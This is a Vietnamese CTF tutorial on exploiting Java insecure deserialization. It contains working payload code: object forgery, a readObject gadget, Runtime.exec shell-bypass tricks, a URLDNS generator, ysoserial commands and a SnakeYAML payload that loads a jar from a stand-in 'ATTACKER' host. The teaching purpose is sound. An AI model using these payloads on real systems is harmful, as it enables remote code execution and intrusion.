# Insecure Deserialization với Java

Java chỉ chạy được mã khi trong classpath của server có lớp phù hợp để làm gadget. Bài CTF thường thuộc một trong hai kiểu: mã của bài có sẵn một lớp nguy hiểm, hoặc server dùng thư viện cũ có chuỗi gadget nổi tiếng (Apache Commons Collections).

> **Môi trường đã chạy thử:** Eclipse Temurin JDK 21.0.13. Phần sửa đối tượng, lớp có `readObject`, các mẹo cho `Runtime.exec` và URLDNS tự viết đều đã chạy. Các chuỗi gadget của ysoserial và các định dạng khác ở cuối trang chưa thử.

## Mục lục

- [Nhận diện](#nhận-diện)
- [Sửa dữ liệu của đối tượng](#sửa-dữ-liệu-của-đối-tượng)
- [Lớp có readObject trong mã của bài](#lớp-có-readobject-trong-mã-của-bài)
- [Runtime.exec không phải là shell](#runtimeexec-không-phải-là-shell)
- [URLDNS: dò lỗ hổng bằng DNS](#urldns-dò-lỗ-hổng-bằng-dns)
- [Chuỗi gadget dựng sẵn với ysoserial](#chuỗi-gadget-dựng-sẵn-với-ysoserial)
- [Các định dạng khác của Java](#các-định-dạng-khác-của-java)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Tham khảo](#tham-khảo)

## Nhận diện

- Byte đầu `AC ED 00 05`, mã hoá base64 thành `rO0AB`. Nén gzip trước rồi mới base64 thì bắt đầu bằng `H4sI`.
- Header `Content-Type: application/x-java-serialized-object`.
- Gửi dữ liệu rác thì gặp `java.io.StreamCorruptedException: invalid stream header` (đã thử).

Giải base64 rồi xem dạng hex là đọc được tên lớp và tên trường. Ví dụ một đối tượng `User`:

```text
rO0ABXNyAARVc2VyAAAAAAAAAAECAAJaAAdpc0FkbWluTAAEbmFtZXQAEkxqYXZhL2xhbmcvU3RyaW5nO3hwAXQABWFkbWlu
```

```bash
echo 'rO0ABXNy...' | base64 -d | xxd
```

Bạn sẽ thấy `User`, `isAdmin`, `name`, `java/lang/String`, `admin` nằm lẫn trong các byte. Trường kiểu `boolean` được ghi kiểu `Z`, chuỗi được ghi kiểu `L` kèm tên lớp.

## Sửa dữ liệu của đối tượng

Định dạng của Java chặt chẽ, sửa tay từng byte khá cực. Cách gọn hơn: viết lại một lớp **cùng tên, cùng gói (package), cùng các trường và cùng `serialVersionUID`** với lớp trên server, gán giá trị rồi serialize.

```java
// User.java: chép từ mã nguồn của bài, chỉ giữ lại các trường
import java.io.Serializable;

public class User implements Serializable {
    private static final long serialVersionUID = 1L;   // phải trùng với lớp trên server
    public String name;
    public boolean isAdmin;
}
```

```java
// Tao.java
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;

public class Tao {
    public static void main(String[] args) throws Exception {
        User u = new User();
        u.name = "admin";
        u.isAdmin = true;
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(bo)) {
            out.writeObject(u);
        }
        System.out.println(Base64.getEncoder().encodeToString(bo.toByteArray()));
    }
}
```

Chạy `javac *.java && java Tao`, gửi chuỗi in ra cho server. Kết quả thử: server chào `admin` với quyền admin.

- Lớp nằm trong gói `com.example` thì tệp của bạn cũng phải có dòng `package com.example;` và nằm đúng thư mục `com/example/`.
- Trường `private` vẫn được serialize bình thường, không cần getter hay setter.
- **Không biết `serialVersionUID`?** Cứ bỏ trống rồi gửi thử, server báo lỗi kèm luôn giá trị cần dùng (đã thử):

```text
java.io.InvalidClassException: User; local class incompatible: stream classdesc serialVersionUID = -8951672735792840829, local class serialVersionUID = 1
```

`stream classdesc` là giá trị trong payload của bạn, `local class` là giá trị của lớp trên server. Chép số sau `local class serialVersionUID` vào lớp của bạn rồi tạo lại payload.

## Lớp có readObject trong mã của bài

Trong lúc giải tuần tự hoá, Java tự gọi phương thức `private void readObject(ObjectInputStream in)` của lớp, giống `__wakeup` của PHP. Mã của bài có lớp như sau:

```java
public class Task implements Serializable {
    private static final long serialVersionUID = 1L;
    public String cmd;

    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        Runtime.getRuntime().exec(cmd);
    }
}
```

thì bạn gửi một đối tượng `Task` (tạo như mục trên, lớp `Task` phía bạn chỉ cần trường `cmd`). Chỗ thú vị: server mong nhận một `User`, nhưng phép ép kiểu `(User) in.readObject()` chỉ diễn ra **sau khi** `readObject` của `Task` đã chạy xong. Server báo `ClassCastException`, nhưng lệnh đã chạy rồi (đã thử).

Các phương thức khác cũng tự chạy khi giải tuần tự hoá: `readResolve`, `readExternal` (lớp `Externalizable`), `validateObject`. Ngoài ra, khi dựng lại `HashMap`, `HashSet`, `PriorityQueue`..., Java gọi `hashCode`, `equals` hay `compareTo` của các phần tử bên trong. Đó là nền móng của mọi chuỗi gadget Java, URLDNS ở dưới là ví dụ đơn giản nhất.

## Runtime.exec không phải là shell

`Runtime.getRuntime().exec(String)` tách chuỗi theo dấu cách rồi chạy thẳng chương trình, **không** đi qua shell. Dấu nháy, `>`, `|`, `$()` không có tác dụng gì. Phần lớn gadget của ysoserial gọi đúng hàm này. Kết quả thử:

| Lệnh truyền vào | Kết quả |
|---|---|
| `touch /tmp/x` | Chạy, vì không cần tới shell |
| `sh -c 'id > /tmp/x'` | **Không** chạy: dấu nháy bị tách ra thành từng mảnh |
| `sh -c $@\|sh . echo id > /tmp/x` | Chạy |
| `bash -c {echo,aWQgPiAvdG1wL3g=}\|{base64,-d}\|{bash,-i}` | Chạy |

Vì sao mẹo thứ ba chạy? `exec` tách nó thành `sh`, `-c`, `$@|sh`, `.`, `echo`, `id`, `>`, `/tmp/x`. Shell chạy đoạn `$@|sh`, trong đó `$@` là các đối số còn lại: lệnh `echo` in ra dòng chữ `id > /tmp/x`, rồi chuyển cho `sh` thứ hai chạy như một dòng lệnh hoàn chỉnh. Mẹo thứ tư dùng ngoặc nhọn của bash thay cho dấu cách, và base64 để giấu mọi ký tự đặc biệt. Tạo phần base64 bằng `echo -n 'LỆNH' | base64 -w0` (ví dụ trên là `id > /tmp/x`).

## URLDNS: dò lỗ hổng bằng DNS

Lúc đầu bạn chưa biết server có thư viện gì, có gadget nào. URLDNS chỉ dùng lớp có sẵn trong JDK (`HashMap` và `URL`), không chạy lệnh, chỉ khiến server **tra DNS** một tên miền do bạn theo dõi. Nhận được truy vấn DNS nghĩa là server có giải tuần tự hoá dữ liệu của bạn.

Nguyên lý: `HashMap` khi được dựng lại sẽ tính `hashCode()` của từng khoá, mà `URL.hashCode()` thì tra DNS tên máy trong URL. Tự viết (cùng ý tưởng với URLDNS của ysoserial):

```java
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.Base64;
import java.util.HashMap;

public class URLDNS {
    public static void main(String[] args) throws Exception {
        URL url = new URL("http://" + args[0] + "/");
        Field f = URL.class.getDeclaredField("hashCode");
        f.setAccessible(true);
        HashMap<URL, String> m = new HashMap<>();
        f.set(url, 1234);                    // tránh tự tra DNS ngay lúc tạo payload
        m.put(url, "x");
        f.set(url, -1);                      // buộc server tính lại hashCode, tức là tra DNS
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(bo)) {
            out.writeObject(m);
        }
        System.out.println(Base64.getEncoder().encodeToString(bo.toByteArray()));
    }
}
```

JDK đời mới chặn việc đọc trường riêng của lớp `URL`, chạy thẳng sẽ gặp `InaccessibleObjectException`. Phải mở khoá cho gói `java.net` (đã thử với JDK 21):

```bash
javac URLDNS.java
java --add-opens java.base/java.net=ALL-UNNAMED URLDNS abc123.TEN-MIEN-CUA-BAN
```

Kết quả thử: server giải tuần tự hoá payload thì tra DNS tên miền này (bắt được 2 truy vấn), sau đó mới báo `ClassCastException`. Dùng tên miền của Burp Collaborator hoặc interactsh để thấy truy vấn.

## Chuỗi gadget dựng sẵn với ysoserial

Phần này **chưa thử**. ysoserial sinh payload cho các thư viện phổ biến, mỗi chuỗi chỉ chạy khi thư viện tương ứng có trên server:

| Chuỗi | Thư viện cần có |
|---|---|
| `CommonsCollections5`, `CommonsCollections6`, `CommonsCollections7` | commons-collections 3.1 |
| `CommonsCollections2`, `CommonsCollections4` | commons-collections4 4.0 |
| `CommonsCollections1`, `CommonsCollections3` | commons-collections 3.1, chỉ chạy trên JDK 8 bản cũ |
| `CommonsBeanutils1` | commons-beanutils 1.9.2, commons-collections 3.1, commons-logging |
| `URLDNS` | Không cần gì, chỉ tra DNS |

```bash
java -jar ysoserial-all.jar CommonsCollections6 'sh -c $@|sh . echo id > /tmp/x' | base64 -w0
```

ysoserial cần đào sâu vào bên trong JDK, nên dễ chạy nhất là dùng JDK 8 hoặc 11, ví dụ qua Docker:

```bash
docker run --rm -v "$PWD:/w" -w /w eclipse-temurin:11-jdk java -jar ysoserial-all.jar CommonsCollections6 'touch /tmp/x' | base64 -w0
```

Nếu buộc phải dùng JDK 16 trở lên, thêm các tuỳ chọn `--add-opens` (đặt **trước** `-jar`), như PortSwigger hướng dẫn trong các lab Java:

```bash
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
     --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
     --add-opens=java.base/java.net=ALL-UNNAMED \
     --add-opens=java.base/java.util=ALL-UNNAMED \
     -jar ysoserial-all.jar CommonsCollections4 'touch /tmp/x' | base64 -w0
```

Lệnh truyền cho ysoserial đi qua `Runtime.exec(String)`, nên nhớ các mẹo ở [mục trên](#runtimeexec-không-phải-là-shell).

## Các định dạng khác của Java

Phần này **chưa thử**, để bạn nhận ra khi gặp:

| Thư viện | Dấu hiệu | Ghi chú |
|---|---|---|
| SnakeYAML trước 2.0, `new Yaml().load(...)` | Nhận YAML | Payload kinh điển `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://ATTACKER/"]]]]` nạp tệp jar từ máy bạn |
| `XMLDecoder` | XML bắt đầu bằng `<java version=...>` | XML này mô tả được lời gọi hàm bất kỳ, ví dụ dựng `ProcessBuilder` rồi gọi `start` |
| Jackson bật default typing | JSON có tên lớp, dạng `["com.example.Lop", {...}]` | Cần lớp gadget phù hợp trong classpath |
| XStream | XML có tên lớp Java làm tên thẻ | Nhiều CVE chạy mã, tuỳ phiên bản |

## Khi không thấy kết quả

- **RCE mù:** dùng URLDNS trước để chắc chắn có lỗ hổng. Sau đó thử lệnh `sleep 5` để đo thời gian, rồi mới tới lệnh gửi dữ liệu ra ngoài.
- **`InvalidClassException`:** lệch `serialVersionUID`, chép giá trị từ thông báo lỗi.
- **`ClassNotFoundException`:** server không có lớp hay thư viện đó, đổi sang chuỗi gadget khác.
- **Lệnh có dấu nháy, `>`, `|` không chạy:** xem [Runtime.exec không phải là shell](#runtimeexec-không-phải-là-shell).
- **Payload hỏng giữa đường:** base64 có `+`, `/`, `=`, cần mã hoá URL khi đặt vào URL hay cookie.

## Tham khảo

- [PayloadsAllTheThings: Java Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Java.md)
- [ysoserial](https://github.com/frohoff/ysoserial)
- [PortSwigger: Exploiting insecure deserialization vulnerabilities](https://portswigger.net/web-security/deserialization/exploiting)
